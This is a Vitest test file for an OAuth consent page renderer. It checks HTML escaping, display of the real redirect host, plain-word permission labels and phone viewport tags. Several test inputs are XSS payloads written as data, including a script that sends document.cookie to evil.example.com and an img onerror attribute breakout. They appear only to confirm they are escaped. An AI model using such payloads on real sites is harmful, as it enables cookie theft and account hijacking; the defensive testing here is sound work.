import { describe, expect, it } from "vitest";
import { renderConsentPage, renderErrorPage, renderLoginRequiredPage, escapeHtml } from "../authorize-page";

describe("escapeHtml", () => {
  it("escapes every HTML-significant character", () => {
    expect(escapeHtml(`<script>alert('x')</script>&"`)).toBe(
      "&lt;script&gt;alert(&#39;x&#39;)&lt;/script&gt;&amp;&quot;"
    );
  });
});

describe("renderConsentPage — client_name is attacker-controlled, per oauth.ts's own header", () => {
  it("a malicious client_name cannot break out into a real tag", () => {
    const html = renderConsentPage({
      clientName: `<script>fetch('https://evil.example.com/steal?c='+document.cookie)</script>`,
      clientId: "ulm_client_abc",
      redirectUri: "https://evil.example.com/callback",
      scopes: ["read", "write"],
      hiddenFields: { client_id: "ulm_client_abc" },
      formAction: "/api/mcp/oauth/authorize",
    });
    expect(html).not.toContain("<script>fetch");
    expect(html).toContain("&lt;script&gt;");
  });

  it("shows the real redirect host so a mismatched app is visible before clicking Allow", () => {
    const html = renderConsentPage({
      clientName: "Claude",
      clientId: "ulm_client_abc",
      redirectUri: "https://claude.ai/api/mcp/auth_callback",
      scopes: ["read", "write"],
      hiddenFields: {},
      formAction: "/api/mcp/oauth/authorize",
    });
    expect(html).toContain("claude.ai");
    expect(html).toContain("Claude");
  });

  it("shows the website first and in bold, the app's own name as 'calls itself', and says ULM has not checked it (point 12)", () => {
    const html = renderConsentPage({
      clientName: "Totally Trusted Bank",
      clientId: "ulm_client_abc",
      redirectUri: "https://attacker.example/cb",
      scopes: ["read"],
      hiddenFields: {},
      formAction: "/api/mcp/oauth/authorize",
    });
    expect(html).toContain("<strong>attacker.example</strong>");
    expect(html.indexOf("attacker.example")).toBeLessThan(html.indexOf("Totally Trusted Bank"));
    expect(html).toMatch(/calls itself\s+&ldquo;Totally Trusted Bank&rdquo;/);
    expect(html).toContain("ULM has not checked this app");
  });

  it("falls back to a neutral label when the client registered no name", () => {
    const html = renderConsentPage({
      clientName: null,
      clientId: "ulm_client_abc",
      redirectUri: "https://a.example.com/cb",
      scopes: ["read"],
      hiddenFields: {},
      formAction: "/api/mcp/oauth/authorize",
    });
    expect(html).toContain("Unnamed app");
  });

  it("re-emits every hidden field, escaped, so the POST can re-validate from scratch", () => {
    const html = renderConsentPage({
      clientName: "Claude",
      clientId: "ulm_client_abc",
      redirectUri: "https://a.example.com/cb",
      scopes: ["read"],
      hiddenFields: { state: `"><img src=x onerror=alert(1)>`, code_challenge: "abc123" },
      formAction: "/api/mcp/oauth/authorize",
    });
    expect(html).not.toContain("<img src=x");
    expect(html).toContain('name="code_challenge" value="abc123"');
  });
});

describe("renderErrorPage / renderLoginRequiredPage", () => {
  it("escapes the error message", () => {
    expect(renderErrorPage(`<b>oops</b>`)).not.toContain("<b>oops</b>");
  });

  it("escapes the login URL", () => {
    expect(renderLoginRequiredPage(`/login?next="><script>1</script>`)).not.toContain("<script>1</script>");
  });
});

describe("consent page: the account, the permissions in plain words, phones", () => {
  const base = { clientName: "Claude", clientId: "c", redirectUri: "https://claude.ai/cb", hiddenFields: {}, formAction: "/api/mcp/oauth/authorize" };

  it("shows the signed-in account's email, escaped", () => {
    const html = renderConsentPage({ ...base, scopes: ["read"], accountEmail: "me@example.com" });
    expect(html).toContain("<strong>me@example.com</strong>");
    expect(renderConsentPage({ ...base, scopes: ["read"], accountEmail: "<script>x</script>" })).not.toContain("<script>x");
  });

  it("explains each permission in plain words, and names none it was not asked for", () => {
    const read = renderConsentPage({ ...base, scopes: ["read"] });
    expect(read).toContain("See your books, lessons, cards and reviews");
    expect(read).not.toContain("Change them");
    expect(read).not.toContain("AI work");
    const all = renderConsentPage({ ...base, scopes: ["read", "write", "jobs"] });
    expect(all).toContain("Change them: add and edit");
    expect(all).toContain("Do AI work on your books");
  });

  it("an unknown permission is called unknown, never described as harmless", () => {
    expect(renderConsentPage({ ...base, scopes: ["admin"] })).toContain("An unknown permission");
  });

  it("has a viewport line for phones, on the error and sign-in pages too", () => {
    expect(renderConsentPage({ ...base, scopes: ["read"] })).toContain('name="viewport"');
    expect(renderErrorPage("x")).toContain('name="viewport"');
    expect(renderLoginRequiredPage("/login")).toContain('name="viewport"');
  });
});
